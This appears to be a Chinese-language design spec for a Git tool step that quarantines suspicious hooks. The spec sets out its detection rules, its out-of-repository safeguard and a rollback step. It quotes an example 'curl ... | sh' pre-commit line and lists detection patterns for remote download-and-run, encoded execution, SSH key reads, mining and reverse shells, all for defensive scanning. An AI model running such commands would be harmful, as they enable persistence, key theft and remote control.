# QuarantineHooks · 隔离可疑 hooks

| 项 | 值 |
|---|---|
| Tier | T2（需快照兜底） |
| 关联维度 | D16 Hooks |
| requiresCapabilities | `not-bare` |
| 顺序 | 70 |

## 治什么病

hooks 在你每次 commit / checkout / push 时自动执行任意代码。一个
`curl http://x/y.sh | sh` 的 pre-commit，就是一条不易察觉的持久化入口。

## 判定依据（只读）

扫描 `core.hooksPath`（默认 `.git/hooks`）下**非 `.sample`** 的文件，匹配：

| 模式 | 含义 |
|---|---|
| `(curl\|wget) ... \| sh` | 远程下载后立即执行 |
| `base64 -d ... \|` | 编码后执行 |
| `FromBase64String.*iex` | PowerShell 解码执行 |
| `powershell ... -enc` | 编码命令执行 |
| `cat ... id_rsa` | 读取 SSH 私钥 |
| `stratum+tcp://` | 挖矿 |
| `nc -e` / `/dev/tcp/` | 反弹 shell |

**判定标准刻意保守**：只抓真正的执行/外联行为，不抓注释里提到关键词。
放宽会制造大量假阳性，把正常 hook 也挪走——那比不做更糟。

## 越界保护

`core.hooksPath` 指向仓库外时**直接返回不适用**。盲目移动会动到仓库外的文件。

## 执行

把可疑 hook 移入 `.git/hooks-quarantine/`，保原名与 mtime。

**绝不删除**：hooks 可能含用户自己的自动化逻辑，隔离即可，需要时一键移回。

## 补偿

从 `.git/hooks-quarantine/` 移回原位置。原位置已存在同名文件则跳过（不覆盖）。